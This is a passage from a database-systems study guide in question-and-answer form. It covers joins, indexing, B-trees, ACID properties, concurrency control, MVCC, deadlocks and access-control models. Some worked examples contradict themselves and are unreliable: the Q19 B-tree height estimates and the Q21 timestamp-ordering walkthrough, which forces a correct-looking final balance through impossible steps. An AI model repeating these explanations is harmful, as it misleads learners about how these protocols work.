| Cost-Based | Moderate | Good | Most queries |
| Exhaustive | Very slow | Optimal | Small queries |
| Dynamic Programming | Slow | Optimal | < 10 joins |
| Greedy | Fast | Approximate | Large queries |
| Genetic | Moderate | Near-optimal | Very complex |

---

## Q15. Types of Joins

**1. Inner Join:**
- Returns matching rows from both tables
- Most common
```sql
SELECT * FROM A INNER JOIN B ON A.id = B.id
```

**2. Left Outer Join (Left Join):**
- All rows from left table
- Matching rows from right
- NULL for non-matches
```sql
SELECT * FROM A LEFT JOIN B ON A.id = B.id
```

**3. Right Outer Join (Right Join):**
- All rows from right table
- Matching rows from left
- NULL for non-matches
```sql
SELECT * FROM A RIGHT JOIN B ON A.id = B.id
```

**4. Full Outer Join:**
- All rows from both tables
- NULL where no match
```sql
SELECT * FROM A FULL OUTER JOIN B ON A.id = B.id
```

**5. Cross Join (Cartesian Product):**
- All combinations
- No join condition
```sql
SELECT * FROM A CROSS JOIN B
```

**6. Natural Join:**
- Joins on all common columns
- Implicit condition
```sql
SELECT * FROM A NATURAL JOIN B
```

**7. Self Join:**
- Table joined with itself
```sql
SELECT * FROM Employee E1 JOIN Employee E2 ON E1.mgr_id = E2.emp_id
```

**8. Equi Join:**
- Join with equality condition
- Subset of theta join

**9. Theta Join:**
- Join with any comparison operator (=, <, >, etc.)

**10. Semi Join:**
- Returns rows from left where match exists in right
- No duplicate columns

**11. Anti Join:**
- Returns rows from left with NO match in right

---

## Q16. Attributes and Types of Indexing

**Attributes of Indexing:**

1. **Search Key:** Attribute(s) used for looking up records
2. **Index Entry:** Consists of search key and pointer
3. **Data Pointer:** Points to actual data record
4. **Index File:** Separate file storing index
5. **Order:** Sorted or unsorted
6. **Density:** Sparse or dense
7. **Level:** Single-level or multi-level
8. **Uniqueness:** Unique or non-unique keys

**Types of Indexing:**

**Based on Ordering:**
1. **Ordered Index:** Sorted search keys
2. **Hash Index:** Hash function based

**Based on Density:**
1. **Dense Index:**
   - Entry for every search key
   - Larger size
   - Faster search

2. **Sparse Index:**
   - Entry for some search keys
   - Smaller size
   - Requires ordered file

**Based on Field:**
1. **Primary Index:**
   - On primary key
   - Ordered file
   - Sparse index
   - One per table

2. **Clustering Index:**
   - On non-key ordered field
   - Groups similar records
   - One entry per distinct value

3. **Secondary Index:**
   - On any field
   - Must be dense
   - Multiple per table

**Based on Levels:**
1. **Single-Level Index:**
   - One level of indirection
   - Simple but limited

2. **Multi-Level Index:**
   - Index on index
   - Tree structures (B-tree, B+tree)
   - Logarithmic search

**Based on Data Structure:**
1. **B-Tree Index**
2. **B+ Tree Index**
3. **Hash Index**
4. **Bitmap Index**
5. **Function-Based Index**
6. **Composite Index**

---

## Q17. Advantages and Disadvantages of Indexing

**Advantages:**

1. **Faster Retrieval:**
   - Quick data lookup
   - Logarithmic search time
   - Reduces disk I/O

2. **Efficient Sorting:**
   - Pre-sorted data
   - ORDER BY optimization

3. **Unique Constraints:**
   - Enforces uniqueness
   - Prevents duplicates

4. **Better Joins:**
   - Faster join operations
   - Reduced comparison overhead

5. **Range Queries:**
   - Efficient range searches
   - BETWEEN, >, < operations

6. **Improved Performance:**
   - SELECT queries faster
   - GROUP BY optimization

7. **Referential Integrity:**
   - Foreign key enforcement
   - Faster constraint checking

**Disadvantages:**

1. **Slower Writes:**
   - INSERT overhead
   - UPDATE complexity
   - DELETE maintenance

2. **Storage Overhead:**
   - Additional disk space (10-20% of data)
   - Multiple indexes multiply cost

3. **Maintenance Cost:**
   - Index rebuilding needed
   - Fragmentation issues
   - Regular optimization required

4. **Memory Usage:**
   - Indexes loaded in memory
   - Reduces available RAM

5. **Complex Decision:**
   - Choosing right indexes difficult
   - Too many hurt performance

6. **Update Overhead:**
   - Must update all affected indexes
   - Slows transactions

7. **Lock Contention:**
   - More locking required
   - Concurrency issues

**When to Use Indexes:**
- Large tables
- Frequent SELECT operations
- WHERE clauses on specific columns
- JOIN columns
- Foreign keys

**When NOT to Use Indexes:**
- Small tables
- Frequent INSERT/UPDATE/DELETE
- Columns with low selectivity
- Rarely queried columns

---

## Q18. B-Tree vs Binary Search Tree

**B-Tree:**
- Multi-way search tree
- Multiple keys per node
- Balanced automatically
- Designed for disk storage
- Order/degree: Max children per node

**Properties:**
- All leaves at same level
- Each node has n keys, n+1 children
- Keys sorted within node
- Minimum degree t: Each node has t-1 to 2t-1 keys

**Binary Search Tree:**
- Binary tree
- One key per node
- May be unbalanced
- In-memory structure
- Left < Parent < Right

**Complexity Comparison:**

| Operation | Binary Search Tree | B-Tree |
|-----------|-------------------|--------|
| Search (Balanced) | O(log₂ n) | O(log_t n) |
| Search (Unbalanced) | O(n) | O(log_t n) |
| Insert (Balanced) | O(log₂ n) | O(log_t n) |
| Insert (Unbalanced) | O(n) | O(log_t n) |
| Delete (Balanced) | O(log₂ n) | O(log_t n) |
| Delete (Unbalanced) | O(n) | O(log_t n) |
| Space | O(n) | O(n) |

**Detailed Comparison:**

| Feature | BST | B-Tree |
|---------|-----|--------|
| Keys per node | 1 | Multiple (t-1 to 2t-1) |
| Children | 2 | Multiple (t to 2t) |
| Height | log₂ n to n | log_t n |
| Balance | Not guaranteed | Always balanced |
| Disk I/O | High | Low |
| Memory usage | Lower | Higher per node |
| Best for | In-memory | Disk-based |
| Example | Expression trees | Database indexes |

**Example:**

For 1000 elements:
- **BST (balanced):** Height = log₂1000 ≈ 10 levels
- **B-Tree (order 100):** Height = log₁₀₀1000 ≈ 2 levels

**Disk accesses:**
- BST: Up to 10 disk reads
- B-Tree: Up to 2 disk reads (significantly better!)

---

## Q19. Degree vs Order of B-Tree & Height Comparison

**Degree of B-Tree:**
- **Definition:** Minimum number of children a non-leaf node can have
- If degree = d, node has d to 2d children
- Node has (d-1) to (2d-1) keys

**Order of B-Tree:**
- **Definition:** Maximum number of children a node can have
- If order = m, node has ⌈m/2⌉ to m children
- Node has ⌈m/2⌉-1 to m-1 keys

**Relationship:**
- Order (m) = 2 × Degree (d)
- Degree (d) = Order (m) / 2

**Key Differences:**

| Feature | Degree (d) | Order (m) |
|---------|-----------|----------|
| Definition | Minimum children | Maximum children |
| Children range | d to 2d | ⌈m/2⌉ to m |
| Keys range | d-1 to 2d-1 | ⌈m/2⌉-1 to m-1 |
| Usage | Academic | Practical |

**Height Comparison for 19 Nodes:**

**B-Tree of Order 5:**
- Maximum children per node: 5
- Maximum keys per node: 4
- Minimum keys per node (non-root): 2

Possible structures:
```
Best case (minimum height):
Level 1: Root with 4 keys (5 children)
Level 2: 5 nodes with 4 keys each
Total nodes: 1 + 5 = 6 nodes (too few)

Practical arrangement:
Level 1: Root with 2 keys (3 children)
Level 2: 3 nodes with ~6 keys each distributed
Or multiple levels needed

Height = 2-3 levels
```

**B-Tree of Degree 2:**
- Degree = 2
- Order = 2 × 2 = 4
- Children: 2 to 4
- Keys: 1 to 3

```
Best case:
Level 1: Root with 3 keys (4 children)
Level 2: 4 nodes with 3 keys each = 12 keys
Level 3: Additional nodes for remaining

Height = 3-4 levels
```

**Comparison:**
- **Order 5 B-Tree:** Height = 2-3 (can hold more keys per node)
- **Degree 2 B-Tree:** Height = 3-4 (fewer keys per node)

**General Formula:**
Height ≈ log_t(n) where t is branching factor

For Order 5: t ≈ 3, height ≈ log₃19 ≈ 2.68 → 3 levels
For Degree 2 (Order 4): t ≈ 2, height ≈ log₂19 ≈ 4.25 → 5 levels

**Conclusion:** Higher order/degree → Lower height → Fewer disk accesses

---

## Q20. ACID Properties with Examples

**A - Atomicity:**

**Definition:** Transaction is all-or-nothing. Either all operations complete or none.

**Example:**
```
Bank Transfer: Transfer $100 from Account A to Account B

Transaction:
1. Debit $100 from A
2. Credit $100 to B

Atomicity ensures:
- Both steps complete, OR
- Neither step completes
- NO partial completion (money can't disappear)

If system crashes after step 1:
- Transaction rolls back
- A is restored
- No money lost
```

**Implementation:**
- Transaction logs
- Rollback mechanisms
- Commit/abort protocols

---

**C - Consistency:**

**Definition:** Transaction brings database from one valid state to another. Integrity constraints maintained.

**Example:**
```
Bank accounts must have balance ≥ 0

Transaction: Withdraw $500 from account with $300

Consistency ensures:
- Check balance before withdrawal
- Violation detected
- Transaction rejected
- Database remains consistent (balance ≥ 0 constraint maintained)

Valid transaction:
Initial: A=$1000, B=$500, Total=$1500
Transfer $200 from A to B
Final: A=$800, B=$700, Total=$1500 ✓
Total money conserved (consistency maintained)
```

**Constraints Checked:**
- Domain constraints
- Referential integrity
- Business rules

---

**I - Isolation:**

**Definition:** Concurrent transactions don't interfere. Each transaction appears to execute alone.

**Example:**
```
Two customers booking last seat on flight

Without Isolation:
T1: Check seats (1 available)
T2: Check seats (1 available)
T1: Book seat (seats = 0)
T2: Book seat (seats = -1) ✗ OVERBOOKED!

With Isolation:
T1: Lock, Check seats (1 available)
T1: Book seat (seats = 0)
T1: Unlock
T2: Lock, Check seats (0 available)
T2: Reject booking ✓

Result: Proper serialization, no double-booking
```

**Isolation Levels:**
- Read Uncommitted
- Read Committed
- Repeatable Read
- Serializable

---

**D - Durability:**

**Definition:** Once committed, changes are permanent. Survive system failures.

**Example:**
```
Customer completes purchase online

Transaction:
1. Deduct inventory
2. Charge credit card
3. Create order
4. COMMIT

After commit:
- Power failure occurs
- System restarts
- Order still exists ✓
- Payment recorded ✓
- Inventory updated ✓

Implementation:
- Transaction logs written to disk before commit
- Changes written to persistent storage
- Recovery procedures restore committed data
```

**Mechanisms:**
- Write-ahead logging
- Checkpoints
- Backup and recovery

---

**Complete Example: Online Shopping**

```
Transaction: Buy laptop for $1000

BEGIN TRANSACTION
  -- Atomicity: All or nothing
  1. Check inventory (laptop available)
  2. Deduct $1000 from customer account
  3. Add $1000 to store account
  4. Decrement laptop inventory
  5. Create order record
  
  -- Consistency: Check constraints
  IF customer_balance < 0 THEN ROLLBACK
  IF laptop_inventory < 0 THEN ROLLBACK
  
  -- Isolation: Lock resources
  LOCK customer_account
  LOCK laptop_inventory
  
  -- Execute operations
  UPDATE accounts SET balance = balance - 1000 WHERE id = customer_id
  UPDATE accounts SET balance = balance + 1000 WHERE id = store_id
  UPDATE inventory SET quantity = quantity - 1 WHERE product = 'laptop'
  INSERT INTO orders VALUES (...)
  
  UNLOCK ALL
  
  -- Durability: Write log to disk
  WRITE log entries to disk
  
COMMIT TRANSACTION

-- After commit: Changes permanent even if crash occurs
```

---

## Q21. Lost Update Problem & Timestamp Protocol

**Lost Update Problem:**

Occurs when two transactions read the same data and both update it, causing one update to overwrite the other.

**Example:**
```
Initial: Account Balance = $1000

T1: Deposit $100          T2: Deposit $200
T1: Read(balance)         
    balance = 1000        
                         T2: Read(balance)
                             balance = 1000
T1: balance = 1000+100   
T1: Write(balance)       
    balance = 1100       
                         T2: balance = 1000+200
                         T2: Write(balance)
                             balance = 1200

Final Balance: $1200 (Should be $1300)
T1's update LOST!
```

**Resolution using Timestamp Protocol:**

**Timestamp Ordering Protocol:**
- Each transaction gets unique timestamp when it starts
- System maintains read-timestamp (RTS) and write-timestamp (WTS) for each data item
- Ensures serializable schedule based on timestamp order

**Rules:**

**Read Operation:**
```
If TS(T) < WTS(X):
    Transaction T reading data X modified by newer transaction
    → Reject and rollback T
Else:
    Execute Read
    RTS(X) = max(RTS(X), TS(T))
```

**Write Operation:**
```
If TS(T) < RTS(X):
    Transaction T writing data X already read by newer transaction
    → Reject and rollback T
Else if TS(T) < WTS(X):
    Transaction T writing data X already written by newer transaction
    → Reject and rollback T
Else:
    Execute Write
    WTS(X) = TS(T)
```

**Solving Lost Update:**

```
Initial: Balance = $1000, RTS(Balance) = 0, WTS(Balance) = 0

T1 (TS=1): Deposit $100    T2 (TS=2): Deposit $200

T1: Read(Balance)
    TS(T1)=1 > WTS(Balance)=0 ✓
    Execute Read, balance=1000
    RTS(Balance) = max(0,1) = 1

T2: Read(Balance)
    TS(T2)=2 > WTS(Balance)=0 ✓
    Execute Read, balance=1000
    RTS(Balance) = max(1,2) = 2

T1: Write(Balance=1100)
    TS(T1)=1 < RTS(Balance)=2 ✗
    → ABORT T1 (newer transaction already read)
    
T1 RESTARTED with TS=3:
T1: Read(Balance) [current value = 1000]
    Execute Read

T2: Write(Balance=1200)
    TS(T2)=2 > RTS(Balance)=2 ✓
    TS(T2)=2 > WTS(Balance)=0 ✓
    Execute Write, Balance=1200
    WTS(Balance) = 2

T1: Write(Balance=1100)
    TS(T1)=3 > RTS(Balance)=2 ✓
    TS(T1)=3 > WTS(Balance)=2 ✓
    BUT Balance = 1200 + 100 = 1300
    WTS(Balance) = 3

Final Balance: $1300 ✓ CORRECT!
```

**Advantages:**
- No deadlocks
- Ensures serializability
- Prevents lost updates

**Disadvantages:**
- Many rollbacks
- Starvation possible
- Overhead of timestamps

---

## Q22. Concurrency Control Techniques Comparison

**1. Lock-Based Protocols:**

**Two-Phase Locking (2PL):**
- Growing phase: Acquire locks
- Shrinking phase: Release locks
- Prevents inconsistency
- May cause deadlocks

**Variants:**
- Basic 2PL
- Conservative 2PL
- Strict 2PL
- Rigorous 2PL

**2. Timestamp-Based Protocols:**

**Timestamp Ordering:**
- Each transaction has timestamp
- Orders transactions
- No locks needed
- May cause rollbacks

**3. Multiversion Concurrency Control (MVCC):**

- Multiple versions of data
- Readers don't block writers
- Writers don't block readers
- Higher storage overhead

**4. Optimistic Concurrency Control:**

**Three Phases:**
- Read: Transaction reads freely
- Validate: Check for conflicts
- Write: Apply changes if validated

**Comparison Table:**

| Technique | Deadlock | Performance | Overhead | Best For |
|-----------|----------|-------------|----------|----------|
| 2PL | Possible | Moderate | Lock management | High contention |
| Timestamp | No | Good | Timestamp management | Low contention |
| MVCC | No | Excellent | Storage | Read-heavy |
| Optimistic | No | Excellent | Validation | Low conflict |

**Detailed Comparison:**

**Lock-Based vs Timestamp:**
- Locks: Better for high contention
- Timestamp: No deadlocks but more aborts

**MVCC vs 2PL:**
- MVCC: Readers never wait
- 2PL: Simpler, less storage

**Optimistic vs Pessimistic:**
- Optimistic: Better when conflicts rare
- Pessimistic (locks): Better when conflicts common

**Use Cases:**

1. **Banking (High conflict):** Strict 2PL
2. **Social Media (Read-heavy):** MVCC
3. **Scientific Computing (Low conflict):** Optimistic
4. **Inventory Management:** Timestamp-based

---

## Q23. MVCC and SQL

**MVCC (Multiversion Concurrency Control):**

Maintains multiple versions of data items to allow concurrent access without locking.

**SQL Databases Using MVCC:**

1. **PostgreSQL:** Default concurrency control
2. **Oracle:** Uses MVCC with undo segments
3. **MySQL (InnoDB):** MVCC for READ COMMITTED and REPEATABLE READ
4. **SQL Server:** Snapshot Isolation (MVCC variant)
5. **MongoDB:** Uses MVCC

**How MVCC Works in SQL:**

**1. Version Creation:**
```sql
Initial: Balance = $1000 (Version 1)

T1: BEGIN TRANSACTION (TS=1)
T1: UPDATE Account SET Balance = 1100 WHERE ID=1
    Creates Version 2 (visible only to T1)
    Version 1 still visible to others

T2: BEGIN TRANSACTION (TS=2)
T2: SELECT Balance FROM Account WHERE ID=1
    Reads Version 1 (Balance = $1000)
    T2 doesn't see T1's uncommitted changes

T1: COMMIT
    Version 2 now visible to new transactions
    Version 1 can be garbage collected

T3: BEGIN TRANSACTION (TS=3)
T3: SELECT Balance FROM Account WHERE ID=1
    Reads Version 2 (Balance = $1100)
```

**2. PostgreSQL Example:**

```sql
-- Enable MVCC (default in PostgreSQL)

-- Transaction 1
BEGIN;
UPDATE products SET price = 150 WHERE id = 1;
-- Creates new version, old version still accessible

-- Transaction 2 (concurrent)
BEGIN;
SELECT price FROM products WHERE id = 1;
-- Sees old version (price before update)
-- No blocking!

-- T1 commits
COMMIT; -- (in T1)

-- T2 still sees old version (snapshot isolation)
SELECT price FROM products WHERE id = 1;

COMMIT; -- (in T2)

-- New transaction sees updated version
BEGIN;
SELECT price FROM products WHERE id = 1; -- Shows 150
```

**3. Isolation Levels Using MVCC:**

**READ COMMITTED:**
```sql
SET TRANSACTION ISOLATION LEVEL READ COMMITTED;
BEGIN;
-- Sees all committed changes
-- Each statement gets fresh snapshot
SELECT * FROM accounts;
```

**REPEATABLE READ:**
```sql
SET TRANSACTION ISOLATION LEVEL REPEATABLE READ;
BEGIN;
-- Sees snapshot from transaction start
-- Consistent throughout transaction
SELECT * FROM accounts; -- Snapshot 1
-- Other transactions commit changes
SELECT * FROM accounts; -- Still sees Snapshot 1
COMMIT;
```

**SERIALIZABLE:**
```sql
SET TRANSACTION ISOLATION LEVEL SERIALIZABLE;
BEGIN;
-- Strictest isolation
-- Detects conflicts that violate serializability
SELECT * FROM accounts WHERE balance > 1000;
UPDATE accounts SET balance = balance + 100;
COMMIT; -- May fail if conflict detected
```

**Advantages in SQL:**

1. **No Read Locks:** Readers don't block writers
2. **No Write Locks on Reads:** Writers don't block readers
3. **Consistent Snapshots:** Each transaction sees consistent data
4. **Better Concurrency:** Multiple transactions proceed simultaneously

**Implementation Details:**

**PostgreSQL:**
- Each row has hidden columns: xmin (creating transaction), xmax (deleting transaction)
- VACUUM cleans old versions

**Oracle:**
- Undo segments store old versions
- Automatic version management

**MySQL InnoDB:**
- Uses undo logs
- Row versioning with transaction IDs

**Example with Visibility:**

```sql
-- Initial state
id | balance | xmin | xmax
1  | 1000    | 100  | ∞

-- T1 (TS=150) updates
UPDATE accounts SET balance = 1100 WHERE id =
1;

-- New version created
id | balance | xmin | xmax
1  | 1000    | 100  | 150  (marked deleted by T1)
1  | 1100    | 150  | ∞    (created by T1)

-- T2 (TS=140) reading
SELECT balance FROM accounts WHERE id = 1;
-- Sees xmin=100 version (visible to TS < 150)
-- Returns 1000

-- T3 (TS=160) reading (after T1 commits)
SELECT balance FROM accounts WHERE id = 1;
-- Sees xmin=150 version (visible to TS >= 150)
-- Returns 1100
```

---

## Q24. Objectives of Concurrency Control & Deadlock Handling

**Key Objectives of Concurrency Control:**

**1. Data Consistency:**
- Maintain database integrity
- Enforce ACID properties
- Prevent anomalies

**2. Maximizing Throughput:**
- Allow maximum concurrent transactions
- Reduce waiting time
- Optimize resource utilization

**3. Preventing Conflicts:**
- Lost updates
- Dirty reads
- Non-repeatable reads
- Phantom reads

**4. Fairness:**
- No transaction starvation
- Equitable resource allocation
- Reasonable waiting times

**5. Deadlock Avoidance/Resolution:**
- Prevent or handle deadlocks
- Minimize rollbacks

**6. Serializability:**
- Ensure concurrent execution equivalent to serial execution
- Maintain correctness

---

**Deadlock Handling:**

**What is Deadlock:**

Situation where two or more transactions wait indefinitely for each other to release locks.

**Example:**
```
T1: Lock(A)          T2: Lock(B)
T1: Request Lock(B)  T2: Request Lock(A)
    WAIT...              WAIT...
    
Both wait forever! ← DEADLOCK
```

**Deadlock Handling Strategies:**

**1. Deadlock Prevention:**

Ensure at least one deadlock condition cannot hold.

**Four Deadlock Conditions (Must prevent at least one):**
- Mutual Exclusion
- Hold and Wait
- No Preemption
- Circular Wait

**Techniques:**

a) **Conservative 2PL:**
```
Acquire ALL locks at beginning
If any lock unavailable, release all and retry
→ Prevents Hold-and-Wait
```

b) **Ordering Locks:**
```
Order all resources: A < B < C
Always acquire in order
T1: Lock A, then B
T2: Lock A, then B
→ Prevents Circular Wait
```

c) **Timeout:**
```
If transaction waits too long:
    Abort transaction
    Release all locks
    Retry
```

**2. Deadlock Avoidance:**

Make decisions dynamically to avoid deadlock.

**Wait-Die Scheme (Non-preemptive):**
```
If TS(Ti) < TS(Tj):  // Ti older
    Ti waits for Tj
Else:
    Ti dies (aborted), restarts with same timestamp
```

**Wound-Wait Scheme (Preemptive):**
```
If TS(Ti) < TS(Tj):  // Ti older
    Tj wounded (aborted), Ti gets resource
Else:
    Ti waits for Tj
```

**Example:**
```
T1 (TS=1) locks A
T2 (TS=2) locks B

T1 requests B:
Wait-Die: T1 older → T1 waits
Wound-Wait: T1 older → T2 aborted, T1 gets B

T2 requests A:
Wait-Die: T2 younger → T2 dies
Wound-Wait: T2 younger → T2 waits
```

**3. Deadlock Detection:**

Allow deadlocks, detect them, and resolve.

**Wait-For Graph:**
```
Nodes: Transactions
Edges: T1 → T2 (T1 waits for T2)

Detection: Check for cycles
If cycle found → Deadlock exists
```

**Example:**
```
T1 locks A, wants B
T2 locks B, wants C
T3 locks C, wants A

Wait-For Graph:
T1 → T2 → T3 → T1 (CYCLE! Deadlock detected)
```

**Detection Algorithm:**
```
periodically:
    construct wait-for graph
    run cycle detection
    if cycle found:
        select victim transaction
        abort victim
        release locks
```

**4. Deadlock Recovery:**

Once detected, resolve by:

a) **Victim Selection:**
- Choose transaction to abort
- Criteria:
  - Minimum cost
  - Least work done
  - Youngest transaction
  - Least locks held

b) **Rollback:**
- Complete rollback: Abort entirely
- Partial rollback: Undo until deadlock broken

c) **Starvation Prevention:**
- Track abort count
- Give priority to frequently aborted transactions

**Comparison:**

| Strategy | Overhead | Performance | Complexity |
|----------|----------|-------------|------------|
| Prevention | Low | Poor | Simple |
| Avoidance | Moderate | Good | Moderate |
| Detection | High | Good | Complex |

**Best Practices:**
- Use timeouts for simple systems
- Detection for complex systems
- Combine multiple techniques
- Monitor and tune parameters

---

## Q25. Token-Based and Multi-Factor Access Control

**Token-Based Access Control:**

Uses security tokens to authenticate and authorize users.

**How It Works:**

**1. Authentication:**
```
User → Login credentials → Server
Server validates
Server generates token
Server → Token → User
```

**2. Authorization:**
```
User → Request + Token → Server
Server validates token
Server checks permissions
Server → Response → User
```

**Types of Tokens:**

**a) Session Tokens:**
- Created after login
- Stored in cookies/local storage
- Expire after timeout
- Example: PHPSESSID

**b) JWT (JSON Web Tokens):**
```
Structure: header.payload.signature

header: {"alg": "HS256", "typ": "JWT"}
payload: {"user_id": "123", "role": "admin", "exp": 1234567890}
signature: HMACSHA256(header + payload, secret)
```

**c) OAuth Tokens:**
- Access tokens
- Refresh tokens
- Used for third-party access

**d) API Keys:**
- Unique identifier
- Used for API access
- Long-lived

**Example Implementation:**
```
// Login
POST /api/login
{username: "john", password: "pass123"}

Response:
{token: "eyJhbGci0iJIUzI1NiIsInR5cCI6IkpXVCJ9..."}

// Access Resource
GET /api/users
Headers: Authorization: Bearer eyJhbGci0iJIUzI1NiIsInR5cCI6IkpXVCJ9...

// Server validates token and returns data
```

**Advantages:**
- Stateless (JWT)
- Scalable
- Cross-domain support
- Fine-grained control

**Disadvantages:**
- Token theft risk
- Revocation difficult (JWT)
- Storage security needed

---

**Multi-Factor Authentication (MFA):**

Uses multiple independent credentials to verify identity.

**Factors:**

**1. Knowledge Factor (Something You Know):**
- Password
- PIN
- Security questions

**2. Possession Factor (Something You Have):**
- Mobile phone (SMS/App)
- Security token
- Smart card
- USB key

**3. Inherence Factor (Something You Are):**
- Fingerprint
- Face recognition
- Iris scan
- Voice

**4. Location Factor (Somewhere You Are):**
- GPS location
- IP address

**5. Behavior Factor (Something You Do):**
- Typing speed
- Mouse patterns

**Common MFA Methods:**

**1. SMS-Based:**
```
User enters password
System sends OTP to phone
User enters OTP
Access granted
```

**2. App-Based (TOTP):**
```
User enters password
User opens authenticator app (Google Authenticator)
App generates 6-digit code
User enters code
Access granted
```

**3. Push Notification:**
```
User enters password
Push notification to registered device
User approves on device
Access granted
```

**4. Biometric + Password:**
```
User enters password
System requests fingerprint
User provides fingerprint
Access granted
```

**Implementation Example:**

```python
def login_with_mfa(username, password):
    # Step 1: Verify password
    if not verify_password(username, password):
        return "Invalid credentials"
    
    # Step 2: Generate OTP
    otp = generate_otp()
    send_sms(user.phone, otp)
    store_temp(username, otp, expires=300)  # 5 min
    
    return "OTP sent to phone"

def verify_mfa(username, otp):
    stored_otp = get_temp(username)
    if otp == stored_otp:
        token = create_session_token(username)
        return {"success": True, "token": token}
    return {"success": False, "error": "Invalid OTP"}
```

**Advantages:**
- Much more secure
- Reduces unauthorized access
- Protects against password theft
- Compliance requirements (PCI-DSS, HIPAA)

**Disadvantages:**
- User inconvenience
- Implementation complexity
- Cost
- Device dependency

**Best Practices:**
- Use app-based over SMS
- Provide backup codes
- Allow trusted devices
- Implement graceful degradation

---

## Q26. MAC vs DAC

**MAC (Mandatory Access Control):**

Security policy where access rights are centrally controlled by system administrators based on security levels.

**Characteristics:**
- System-enforced
- Users cannot change permissions
- Based on classification levels
- Top-down control

**Security Levels:**
```
Top Secret
Secret
Confidential
Unclassified
```

**Access Rules:**
- **No Read Up:** Cannot read higher classification
- **No Write Down:** Cannot write to lower classification

**Example:**
```
User: Alice (Clearance: Secret)
Documents:
- Doc1 (Confidential) ✓ Can read
- Doc2 (Secret) ✓ Can read
- Doc3 (Top Secret) ✗ Cannot read

Alice cannot change these classifications
```

---

**DAC (Discretionary Access Control):**

Security policy where resource owner controls access permissions.

**Characteristics:**
- User-controlled
- Owners set permissions
- Flexible
- Bottom-up control

**Example:**
```
File: report.doc (Owner: Bob)
Bob sets permissions:
- Alice: Read, Write
- Charlie: Read
- Others: No access

Bob can change these anytime
```

---

**Detailed Comparison:**

| Feature | MAC | DAC |
|---------|-----|-----|
| **Control** | Centralized, System-enforced | Decentralized, Owner-controlled |
| **Flexibility** | Rigid | Flexible |
| **Security** | Very High | Moderate |
| **Complexity** | Complex | Simple |
| **User Control** | No | Yes |
| **Implementation** | Difficult | Easy |
| **Suitable For** | Military, Government | Business, General use |
| **Examples** | SELinux, Classified systems | Windows NTFS, Linux permissions |
| **Policies** | Security levels | ACLs, permissions |
| **Changes** | Admin only | Owner can change |
| **Granularity** | System-wide | Per-object |
| **Cost** | High | Low |

**MAC Example in Detail:**
```
Bell-LaPadula Model (Confidentiality):

Security Levels:
1. Top Secret
2. Secret
3. Confidential
4. Unclassified

Rules:
1. Simple Security (No Read Up):
   Subject at Secret cannot read Top Secret

2. Star Property (No Write Down):
   Subject at Secret cannot write to Confidential

Example:
User: Military Officer (Secret clearance)
- Can read: Unclassified, Confidential, Secret
- Cannot read: Top Secret
- Can write to: Secret, Top Secret
- Cannot write to: Confidential, Unclassified
(Prevents leaking classified info to lower levels)
```

**DAC Example in Detail:**
```
Linux File Permissions:

File: project.txt
Owner: Alice
Group: Developers
Others: Everyone else

Permissions:
Owner: rwx (read, write, execute)
Group: r-x (read, execute)
Others: r-- (read only)

Alice can change to:
Owner: rw-
Group: r--
Others: ---

Using chmod command:
chmod 640 project.txt
```

**When to Use:**

**Use MAC when:**
- High security required
- Military/government
- Need strict compliance
- Prevent data leaks
- Classified information

**Use DAC when:**
- User flexibility needed
- Business environments
- Collaborative work
- Lower security requirements
- Ease of use important

**Hybrid Approach:**
Many systems combine both:
- SELinux adds MAC to Linux (primarily DAC)
- Windows combines NTFS (DAC) with Integrity Levels (MAC-like)

---

## Q27. Role-Based Access Control (RBAC)

**Definition:**
Access decisions based on user roles within organization rather than individual identity.

**Components:**

1. **Users:** Individuals in the system
2. **Roles:** Job functions (Manager, Employee, Admin)
3. **Permissions:** Access rights to resources
4. **Sessions:** User activates subset of roles

**How It Works:**
```
Users → assigned to → Roles → granted → Permissions

Example:
User: John
Role: Database Administrator
Permissions: Create DB, Delete DB, Backup, Restore

User: Alice
Role: Data Analyst
Permissions: SELECT queries only
```

**Example Structure:**
```
Roles:
- CEO: Full access
- Manager: Read all, Write own department
- Employee: Read own data, Write own documents
- Guest: Read public data only

John (Employee) → Employee Role → Limited permissions
John promoted to Manager → Manager Role → Extended permissions
```

**Advantages:**

1. **Simplifies Administration:**
   - Assign role instead of individual permissions
   - One role serves multiple users
   - Example: 100 employees → assign "Employee" role (1 action) vs 100 individual assignments

2. **Scalability:**
   - Easy to onboard new users
   - Just assign appropriate role
   - Permissions automatically inherited

3. **Security:**
   - Principle of least privilege
   - Users get only necessary permissions
   - Reduces accidental access

4. **Compliance:**
   - Easier auditing
   - Role-based reports
   - Meets regulatory requirements (SOX, HIPAA)

5. **Consistency:**
   - Same role = same permissions
   - Reduces errors
   - Standardized access

6. **Easy Maintenance:**
   - Update role once, affects all users
   - No need to update individual permissions

7. **Separation of Duties:**
   - Prevent fraud
   - Example: Role "Requester" cannot also be "Approver"

**Disadvantages:**

1. **Role Explosion:**
   - Too many specific roles
   - Hard to manage
   - Example: "Senior_Developer_Backend_TeamA"

2. **Inflexibility:**
   - Exceptions difficult to handle
   - Temporary access problematic
   - Example: Developer needs one-time admin access

3. **Complex Role Hierarchies:**
   - Inheritance issues
   - Hard to understand relationships
   - May grant unintended permissions

4. **Initial Setup Cost:**
   - Time-consuming to define roles
   - Requires organizational analysis
   - May need restructuring

5. **Static Nature:**
   - Doesn't adapt to dynamic needs
   - Context-unaware
   - Example: Can't restrict based on time/location

6. **Role Assignment Errors:**
   - Wrong role = wrong permissions
   - Human error in assignment
   - May violate principle of least privilege

7. **Maintenance Overhead:**
   - Roles need regular review
   - Must update as organization changes
   - Role creep (accumulating unnecessary permissions)

8. **Complexity in Large Organizations:**
   - Multiple departments
   - Overlapping responsibilities
   - Matrix organizations difficult to model

**Best Practices:**

1. Keep roles simple and intuitive
2. Regular role reviews and audits
3. Document role purposes
4. Use role hierarchies carefully
5. Implement role mining for analysis
6. Combine with ABAC for flexibility
7. Monitor for role creep

**Example Implementation:**

```sql
-- Create roles
CREATE ROLE hr_manager;
CREATE ROLE employee;
CREATE ROLE it_admin;

-- Grant permissions to roles
GRANT SELECT, INSERT, UPDATE ON employees TO hr_manager;
GRANT SELECT ON employees TO employee;
GRANT ALL PRIVILEGES ON *.* TO it_admin;

-- Assign roles to users
GRANT hr_manager TO alice;
GRANT employee TO bob;
GRANT it_admin TO charlie;

-- User activates role in session
SET ROLE hr_manager;
```

---

## Q28. IDS Benefits and Detection Methods

**Benefits of IDS (Intrusion Detection System):**

1. **Threat Detection:**
   - Identifies attacks in real-time
   - Detects known and unknown threats
   - Early warning system

2. **Security Monitoring:**
   - Continuous network surveillance
   - Logs all activities
   - Creates audit trail

3. **Compliance:**
   - Meets regulatory requirements
   - PCI-DSS, HIPAA, SOX
